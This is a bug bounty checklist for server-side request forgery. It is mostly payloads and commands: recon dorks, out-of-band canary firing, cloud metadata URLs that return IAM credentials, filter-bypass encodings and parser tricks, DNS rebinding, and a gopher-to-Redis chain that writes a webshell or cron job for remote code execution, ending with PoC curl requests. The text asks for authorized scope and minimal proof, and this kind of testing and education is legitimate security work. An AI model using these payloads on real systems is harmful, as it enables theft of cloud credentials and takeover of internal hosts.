# Server-Side Request Forgery (SSRF) — Bug Bounty Hunting Checklist

> **Severity mindset:** Blind/OOB-only callback (no internal reach) → Low–Medium. Reading internal services / arbitrary internal HTTP → High. Cloud metadata → IAM creds, or SSRF → RCE (gopher→Redis, internal admin) → Critical. Always push from "the server made a request" toward "I read something I shouldn't, or I ran code."

> **Scope reminder:** Only test targets you're authorized for. Confirm blind SSRF with an **out-of-band callback you control** before probing internal ranges. Do **not** pivot deep into internal networks, dump cloud account data, or pop shells beyond a single proof (`id` / a metadata token / one internal 200). Many programs forbid touching `169.254.169.254` beyond demonstrating reachability — read the policy. One screenshot of leaked IAM creds is a valid critical; wrecking an internal host gets you banned.

---

## Concept Distinctions

| Type | What It Does | Severity |
| --- | --- | --- |
| **Basic / In-band** | Server fetches your URL and reflects the response back to you | Medium–High |
| **Blind** | Server fetches but returns nothing useful — confirm via OOB callback or timing | Low–High |
| **Semi-blind** | No body, but status code / response time / error text leaks internal state | Medium |
| **SSRF → Cloud metadata** | Reach `169.254.169.254` / link-local → steal IAM creds, tokens | High–Critical |
| **SSRF → internal services** | Hit internal HTTP/admin panels, Redis, Elasticsearch, databases | High–Critical |
| **SSRF → RCE** | `gopher://` into Redis/FastCGI/MySQL, or internal deploy console | Critical |
| **CSPT / client-side** | Browser is the requester — different class, see [CSPT](../client/CSPT.md) | varies |

---

## Phase 1 — Recon & Discovery

### 1.1 Google Dorks (passive, zero interaction)
```
site:target.com inurl:url=
site:target.com inurl:uri=
site:target.com inurl:path=
site:target.com inurl:dest=
site:target.com inurl:redirect=
site:target.com inurl:proxy=
site:target.com inurl:fetch=
site:target.com inurl:image=
site:target.com inurl:imageurl=
site:target.com inurl:callback=
site:target.com inurl:webhook=
site:target.com inurl:feed=
site:target.com inurl:load=
inurl:"?url=http" site:target.com
inurl:"import?" site:target.com
```

### 1.2 Historical URL Harvesting → SSRF-prone params
```bash
# Collect all historical URLs
echo "target.com" | gau > urls.txt
echo "target.com" | waybackurls >> urls.txt
echo "target.com" | katana -silent >> urls.txt
cat urls.txt | uro | sort -u > urls_clean.txt

# Keep only URLs whose params match the SSRF master list
grep -aiE '(\?|&)(url|uri|src|source|dest|destination|redirect|redirect_uri|return|returnurl|next|continue|data|reference|ref|site|html|val|validate|domain|callback|webhook|fetch|load|page|feed|host|hostname|port|to|out|view|dir|show|navigation|open|file|document|resource|path|window|image|imageurl|img|preview|proxy|remote|forward|endpoint)=' \
  urls_clean.txt | sort -u > ssrf_candidates.txt
```

### 1.3 High-Value Feature Patterns — Where SSRF Actually Hides
SSRF lives wherever the server fetches something on your behalf. Hunt these first — they pay the most in the wild:
- [ ] **PDF / screenshot / document generators** — if you control any HTML that gets rendered (TCPDF, wkhtmltopdf, Headless Chrome, Puppeteer, Gotenberg), inject `<img>`, `<iframe>`, `<link>`, or `<object>` pointing at an OOB host. One of the most reliable modern SSRF vectors; known $14k+ payouts.
- [ ] **Webhooks / integrations** — "send events to this URL", Slack/Discord/custom webhooks, "test connection" buttons. Often let you control headers/method too (breaks IMDSv2 defenses).
- [ ] **"Import from URL" / "fetch from link"** — avatar/image import, spreadsheet/CSV/doc import, RSS/Atom feeds, OPML, favicon fetch, link unfurling/preview cards.
- [ ] **File-format parsers that embed remote refs** — SVG (`<image href>`, `<use>`), XML/XXE (see [XXE lab](../../../portswigger/server/xxe.md)), Markdown images, HTML email, DOCX/XLSX remote templates, m3u8/HLS playlists.
- [ ] **URL analyzers / validators / shorteners / proxies** — "is this site up?", screenshot services, oEmbed, image proxies (camo-style), CSP report endpoints.
- [ ] **Auth / OAuth / SSO** — `redirect_uri`, `jwks_uri`, OIDC discovery `issuer`, SAML metadata URL, dynamic client registration `logo_uri`.
- [ ] **SSRF-adjacent config** — webhook/callback URLs stored in admin settings, CI/CD source URLs, git clone of attacker URL, package registry mirrors.
- [ ] **Non-GET / non-obvious vectors** — JSON/XML body fields, `Referer`/`X-Forwarded-For`/`X-Forwarded-Host`/`Forwarded`/`True-Client-IP`/`Host` headers, cookies, GraphQL args (`fetch(url:)`), multipart fields.

### 1.4 Parameter Discovery with ffuf / x8
```bash
# Find which params an endpoint accepts (watch for one that triggers an outbound fetch)
ffuf -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt:FUZZ \
  -u 'https://target.com/api/fetch?FUZZ=https://OOB.oast.pro' -mc all -ac

# x8 finds hidden params and is good at body/header params
x8 -u 'https://target.com/api/fetch' -w ssrf-params.txt \
  -X POST -b '{"FUZZ":"https://OOB.oast.pro"}' -H 'Content-Type: application/json'
```

---

## Phase 2 — Detection (confirm it's real before anything else)

### 2.1 Set up your OOB listener FIRST
```bash
# interactsh (projectdiscovery) — gives a unique callback domain + logs DNS/HTTP
interactsh-client -v
# → use the printed *.oast.* domain as your canary in every payload below
```
Or use **Burp Collaborator** (Pro). For a dumb HTTP catch: `nc -lvnp 80` / `python3 -m http.server 80` on a box you own.

### 2.2 Fire the canary into every candidate
```bash
# One-shot across all candidates, swapping the param value for your canary
cat ssrf_candidates.txt | qsreplace "https://CANARY.oast.pro/ping" \
  | xargs -I@ curl -s -o /dev/null -w "%{http_code} @\n" @
# Then watch your interactsh/Collaborator pane for DNS + HTTP hits.
```
- [ ] **HTTP hit received** → full SSRF (server follows your URL). Escalate.
- [ ] **DNS hit only, no HTTP** → still SSRF, but egress-filtered or fetch-then-drop. Note the **source IP** of the DNS/HTTP hit — it reveals cloud provider & internal naming.
- [ ] **Nothing** → try other schemes, headers, and body fields before giving up.

### 2.3 Semi-blind signals (no OOB, no body)
- [ ] **Timing**: internal/alive host vs. filtered/dead host → measurable delay. Port-scan `127.0.0.1` by diffing response times (`6379` fast = Redis present).
- [ ] **Status/error diff**: `200` vs `403` vs connection-refused error strings differ per internal target.
- [ ] **Response length / redirect behavior** changes based on what the server reached.

### 2.4 Nuclei coverage (breadth)
```bash
nuclei -l ssrf_candidates.txt -tags ssrf -o nuclei_ssrf.txt
# Nuclei's interactsh is built in; it auto-correlates OOB callbacks per template.
nuclei -l ssrf_candidates.txt -t http/vulnerabilities/ -tags ssrf,redirect
```

---

## Phase 3 — Internal Targets to Reach

### 3.1 Loopback & internal ranges (basic confirmation)
```
http://127.0.0.1/
http://127.0.0.1:80/   :443 :8080 :8000 :3000 :5000 :9200 :6379 :3306 :5432 :2375
http://localhost/
http://0.0.0.0/
http://[::1]/           ← IPv6 loopback (bypasses many v4-only blocklists)
http://[::ffff:127.0.0.1]/
```

### 3.2 Common internal services worth a knock
```
http://127.0.0.1:9200/_cat/indices       ← Elasticsearch (often unauth)
http://127.0.0.1:2375/version             ← Docker API (unauth = RCE)
http://127.0.0.1:8080/, :8161 (ActiveMQ), :15672 (RabbitMQ mgmt)
http://127.0.0.1:9000/ (SonarQube/php-fpm), :8500 (Consul), :2379 (etcd)
http://127.0.0.1:8086/ (InfluxDB), :5984/_utils (CouchDB)
http://127.0.0.1:6379/  gopher only (Redis — see Phase 6)
http://internal.target.local/ , http://redis , http://db  (service-mesh / k8s DNS names)
```

### 3.3 Cloud Metadata — highest-impact confirmation
> Reach the link-local `169.254.169.254` (or provider variant) and you likely have creds. Grab ONE token/identity as proof — don't exfiltrate further.

**AWS (IMDSv1 — just GET):**
```
http://169.254.169.254/latest/meta-data/
http://169.254.169.254/latest/meta-data/iam/security-credentials/
http://169.254.169.254/latest/meta-data/iam/security-credentials/<ROLE>   ← AccessKey/Secret/Token
http://169.254.169.254/latest/user-data/
http://169.254.169.254/latest/dynamic/instance-identity/document
```
**AWS IMDSv2 (requires a token via PUT first):** only exploitable if your SSRF lets you **control the HTTP method + headers** (many webhook/"custom request" features do):
```
PUT http://169.254.169.254/latest/api/token
    Header: X-aws-ec2-metadata-token-ttl-seconds: 21600
GET http://169.254.169.254/latest/meta-data/iam/security-credentials/<ROLE>
    Header: X-aws-ec2-metadata-token: <token>
```
**GCP (needs header `Metadata-Flavor: Google`):**
```
http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/token
http://metadata.google.internal/computeMetadata/v1/project/project-id
# No-header fallback:
http://metadata.google.internal/computeMetadata/v1/?recursive=true
```
**Azure (header `Metadata: true`):**
```
http://169.254.169.254/metadata/instance?api-version=2021-02-01
http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/
```
**Others:** DigitalOcean `http://169.254.169.254/metadata/v1.json` · Oracle OCI `http://169.254.169.254/opc/v2/instance/` (header `Authorization: Bearer Oracle`) · Alibaba `http://100.100.100.200/latest/meta-data/` · Kubernetes `https://kubernetes.default.svc/` + SA token from `/var/run/secrets/...`.

---

## Phase 4 — Filter Bypass Techniques

> Modern apps rarely allow raw `127.0.0.1`. The win is almost always a **bypass**. Work down this list.

### 4.1 Alternate IP encodings for 127.0.0.1 / 169.254.169.254
```
http://2130706433/            ← decimal (127.0.0.1)
http://0x7f000001/            ← hex
http://0177.0.0.1/            ← octal
http://0x7f.0x0.0x0.0x1/
http://127.1/                 ← short form
http://127.0.0.1.nip.io/      ← wildcard DNS resolves to the embedded IP
http://2852039166/            ← decimal for 169.254.169.254
http://[0:0:0:0:0:ffff:7f00:1]/   ← IPv6-mapped
http://①②⑦.⓪.⓪.①/          ← unicode-digit (parser-dependent)
```

### 4.2 Host confusion / embedded-credentials parser differential
> The classic 2024-era win: the **validator** parses the URL differently from the **HTTP client**. Credentials (`@`), fragments (`#`), backslashes, and whitespace split them.
```
http://expected-host.com@169.254.169.254/
http://169.254.169.254#@expected-host.com/
http://169.254.169.254%2523@expected-host.com/
http://expected-host.com\@169.254.169.254/
http://169.254.169.254\texpected-host.com/
http://expected-host.com%2f%2f169.254.169.254/
http://169.254.169.254%00.expected-host.com/
http://foo@evil.com:80@expected-host.com/   ← which host wins? depends on lib
```
Libraries with known parser-differential SSRF: `parse-url` (CVE-2022-2900), various `dssrf`/validator helpers that strip `@` before checking, and axios `baseURL` override (CVE-2025-27152 — an absolute path overrides `baseURL` and leaks auth headers to your host).

### 4.3 Redirect-based bypass (validator checks only the first URL)
```
# Host a 302 on a domain you own, pointing wherever the filter blocks:
#   https://you.com/r  →  302 Location: http://169.254.169.254/latest/meta-data/
http://you.com/r
```
- [ ] Try **301/302/307/308** — some clients re-POST on 307/308.
- [ ] Chain through an **open redirect on a trusted/allowlisted domain** if the filter uses an allowlist.
- [ ] Even if redirects are blocked, DNS rebinding (4.4) often still works.

### 4.4 DNS rebinding (TOCTOU between validation and request)
> Domain resolves to an **allowed public IP** when validated, then to an **internal IP** when the request actually fires. Use when the app resolves + checks, then later connects.
```
# Services that serve alternating / low-TTL answers:
http://make-1-2-3-4-rebind-127-0-0-1-<rand>.1u.ms/
# Or run your own:  Singularity (NCC Group) automates the rebind.
```
Also effective: **TOCTOU with short TTL** against apps that resolve twice. Note HackTricks tracks a variant that works even when the filter resolves the name only once.

### 4.5 Scheme & wrapper tricks
```
file:///etc/passwd              ← local file read if client honors file://
dict://127.0.0.1:6379/info      ← talk to line-based services
gopher://127.0.0.1:6379/_...    ← arbitrary bytes to a port (see Phase 6)
ftp://, tftp://, ldap://, sftp://, jar:// (Java), netdoc:// (Java)
http://169.254.169.254\@evil    ← backslash scheme confusion
```

### 4.6 Header-based SSRF (when there's no URL param)
```
Host: 169.254.169.254
X-Forwarded-Host: 169.254.169.254
X-Forwarded-For: 127.0.0.1
X-Forwarded-Server / X-Host / X-Real-IP / Forwarded: host=169.254.169.254
True-Client-IP / CF-Connecting-IP: 127.0.0.1
X-Original-URL / X-Rewrite-URL: /internal/admin
```
Route-/Host-confusion SSRF in frameworks (e.g. Next.js CVE-2024-34351 and later) treats a forged `Host` as authoritative for server-side fetches — test proxied/SSR routes with a spoofed Host.

### 4.7 NO_PROXY / proxy-bypass oddities (Node/axios CVE-2025-62718 class)
```
http://localhost.:8080/     ← trailing dot defeats some NO_PROXY matching
http://[::1]:8080/          ← IPv6 loopback skipped by v4 NO_PROXY rules
```

---

## Phase 5 — Modern Stack Notes (what the libs actually do)

- [ ] **Node.js / axios** — `baseURL` does **not** constrain absolute URLs (CVE-2025-27152); auth headers forwarded to attacker host. NO_PROXY trailing-dot/IPv6 bypass (CVE-2025-62718). Check `axios.get(userInput)`, `http-proxy`, `request`, `node-fetch` with follow-redirects on by default.
- [ ] **Next.js** — SSR/image-optimizer/route-proxy SSRF via Host/route confusion (CVE-2024-34351 and successors); self-hosted WebSocket-upgrade proxying in later CVEs. Test `/_next/image?url=`, middleware-rewritten routes.
- [ ] **Java / Spring** — `RestTemplate`/`WebClient`/`URL.openConnection()` honor `jar:`, `netdoc:`, and follow redirects; XXE-driven SSRF via `DocumentBuilder`. SAML/OIDC metadata fetchers are prime.
- [ ] **PHP** — `file_get_contents`, cURL wrappers; `gopher://` supported by cURL (the usual Redis-RCE path, see Phase 6).
- [ ] **Go** — `net/http` default client **follows redirects** and resolves at request time (DNS-rebind friendly); check `http.Get(userURL)`.
- [ ] **Headless renderers** — Puppeteer/Playwright/Chrome-headless and wkhtmltopdf/TCPDF fetch sub-resources server-side; inject via rendered HTML/SVG.

---

## Phase 6 — Escalation: SSRF → RCE & Internal Compromise

### 6.1 gopher:// → Redis → RCE (the canonical blind-SSRF kill chain)
```bash
# 1. Confirm Redis reachable (timing port-scan of 127.0.0.1:6379, or dict://)
#    dict://127.0.0.1:6379/info   → version banner if readable
# 2. Generate a gopher payload (writes a cron job / webshell via CONFIG SET)
python3 gopherus.py --exploit redis
#    → outputs gopher://127.0.0.1:6379/_... URL-encoded Redis commands
# 3. Fire it through the SSRF parameter
curl -s "https://target.com/api/fetch?url=gopher%3A%2F%2F127.0.0.1%3A6379%2F_..."
# Redis CONFIG SET dir + dbfilename → write webshell to web root, or cron to /var/spool/cron
```
Gopherus also targets **FastCGI (php-fpm)**, **MySQL**, **PostgreSQL**, **SMTP**, **Zabbix**.

### 6.2 Other internal RCE/impact paths
- [ ] **Docker API** `:2375` — `POST /containers/create` + start → host RCE (needs method control).
- [ ] **Consul/etcd/Nomad** unauth APIs → register a service/exec → RCE.
- [ ] **Elasticsearch / Kibana** `:9200/:5601` — read indices, older RCE via scripting.
- [ ] **Internal admin panels / CI (Jenkins, GitLab runners)** reachable only from inside → auth bypass or script console.
- [ ] **Cloud metadata creds (Phase 3.3)** → `aws sts get-caller-identity` to prove scope, then STOP.

### 6.3 Pivot chains seen paying in the wild
```
Blind SSRF (image/PDF import)  → interactsh HTTP hit → source IP = EC2
  → method-control via webhook feature → IMDSv2 token → IAM creds → S3/EC2 read  (Critical, $$$$)

url= param → blind SSRF → port-scan 127.0.0.1 → 6379 open
  → gopherus Redis → write webshell → RCE  (Critical)

PDF generator → inject <iframe src=file:///etc/passwd> or <img src=http://169.254...>
  → local file read / metadata in rendered PDF  (High–Critical)

OAuth redirect_uri / jwks_uri → server fetches attacker JWKS → token forgery, or internal reach
```

---

## Phase 7 — Response Validation / PoC

```bash
# Confirm OOB (blind): show the interactsh/Collaborator log line (DNS + HTTP + source IP)

# Confirm in-band internal read:
curl -s "https://target.com/api/fetch?url=http://169.254.169.254/latest/meta-data/" | head

# Confirm metadata creds (AWS) — capture ONE response, redact the secret in the report:
curl -s "https://target.com/api/fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/"

# Confirm RCE proof only (do not go further):
#   webshell → id    OR    sts get-caller-identity to show the role you'd control
```

---

## Phase 8 — Reporting

### Severity Matrix
| Finding | Severity |
| --- | --- |
| Blind SSRF, OOB callback only, no internal reach, no sensitive scheme | Low–Medium |
| SSRF reaching internal HTTP services / port-scan of internal range | Medium–High |
| SSRF reading internal admin/API responses (non-cred) | High |
| SSRF → cloud metadata → IAM/role credentials | Critical |
| SSRF → internal RCE (gopher→Redis, Docker API, admin console) | Critical |
| Unauthenticated SSRF | +1 severity bump |
| `file://` local file read via SSRF | High |

### PoC Checklist Before Submitting
- [ ] Exact request (method, URL, headers, body) that triggers the outbound fetch
- [ ] For blind: Collaborator/interactsh log showing **DNS + HTTP hit and the source IP**
- [ ] For internal reach: one response body proving you hit an internal-only target
- [ ] For metadata: the creds response **with the secret redacted** — state what it grants, don't exfiltrate
- [ ] For RCE: a single `id`/identity proof, nothing destructive
- [ ] Explain the bypass used (why their filter failed) — strengthens the report
- [ ] State impact in business terms (internal data, cloud account, lateral movement)

### Minimal PoC Template
```
Vulnerable endpoint:
POST /api/import  {"imageUrl":"http://169.254.169.254/latest/meta-data/"}

PoC:
curl -s -X POST https://target.com/api/import \
  -H 'Content-Type: application/json' \
  -d '{"imageUrl":"http://169.254.169.254/latest/meta-data/iam/security-credentials/"}'

Response excerpt:
  <role-name>
(then fetching that role returned temporary AWS credentials — secret redacted)

Impact:
The image-import feature performs a server-side fetch of an attacker-controlled
URL with no SSRF protection, allowing access to the EC2 Instance Metadata Service.
An attacker can retrieve IAM role credentials and access the cloud account's
resources within that role's permissions.
```

---

## Parameter Name Master List
```
url, uri, src, source, dest, destination, redirect, redirect_uri, redirecturl,
return, returnurl, returnto, next, continue, data, reference, ref, site, html,
val, validate, domain, callback, callbackurl, webhook, webhook_url, fetch, load,
page, feed, host, hostname, port, to, out, view, dir, show, navigation, open,
file, document, resource, path, window, image, imageurl, img, avatar, logo,
logo_uri, preview, proxy, remote, forward, endpoint, target, link, jump, goto,
jwks_uri, issuer, metadata_url, import, uri_ref, q (in proxy/preview apps)
```

---

## Tool Stack Reference
| Tool | Purpose | Install |
| --- | --- | --- |
| `interactsh-client` | OOB listener (DNS/HTTP callbacks, source IP) | `go install github.com/projectdiscovery/interactsh/cmd/interactsh-client@latest` |
| Burp Collaborator | OOB listener (Pro) — best for blind confirmation | Burp Suite Pro |
| `gau` / `waybackurls` | Historical URL harvesting | `go install github.com/lc/gau/v2/cmd/gau@latest` |
| `qsreplace` | Bulk payload/canary injection | `go install github.com/tomnomnom/qsreplace@latest` |
| `ffuf` / `x8` | Parameter discovery (incl. hidden body/header params) | `go install github.com/ffuf/ffuf/v2@latest` / `cargo install x8` |
| `nuclei` | SSRF template scanning (built-in interactsh) | `go install github.com/projectdiscovery/nuclei/v3/cmd/nuclei@latest` |
| `SSRFmap` | Automated SSRF exploitation (metadata, redis, etc.) | `git clone https://github.com/swisskyrepo/SSRFmap` |
| `Gopherus` | gopher:// payloads (Redis/FastCGI/MySQL/SMTP → RCE) | `git clone https://github.com/tarunkant/Gopherus` |
| `Singularity` | DNS rebinding attack server | `git clone https://github.com/nccgroup/singularity` |
| `nip.io` / `1u.ms` | Wildcard / rebinding DNS helpers | hosted services |

## Key Wordlists (SecLists)
```
Discovery/Web-Content/burp-parameter-names.txt          ← parameter fuzzing
Fuzzing/SSRF/ssrf-*                                       ← SSRF payload lists
Discovery/Web-Content/common-ssrf-params                 ← if present
Miscellaneous/cloud_metadata.txt                         ← metadata endpoints
```

---

## References
- PortSwigger SSRF Theory: https://portswigger.net/web-security/ssrf
- PayloadsAllTheThings SSRF: https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Request%20Forgery
- HackTricks SSRF / URL Format Bypass: https://book.hacktricks.xyz/pentesting-web/ssrf-server-side-request-forgery
- SSRF bible / cloud metadata endpoints: https://gist.github.com/Bu5hm4n (and PayloadsAllTheThings cloud section)
- Intigriti — Advanced SSRF Exploitation: https://www.intigriti.com/researchers/blog/hacking-tools/ssrf-a-complete-guide-to-exploiting-advanced-ssrf-vulnerabilities
- YesWeHack — Ultimate SSRF Bug Bounty guide: https://www.yeswehack.com/learn-bug-bounty/server-side-request-forgery-ssrf
- axios SSRF (CVE-2025-27152 baseURL override; CVE-2025-62718 NO_PROXY): vendor advisory / GHSA
- Next.js SSRF (CVE-2024-34351 host/route confusion): GitHub Security Advisory
- SSRFmap: https://github.com/swisskyrepo/SSRFmap · Gopherus: https://github.com/tarunkant/Gopherus
- Local lab notes: [PortSwigger SSRF lab guide](../../../portswigger/server/ssrf.md)
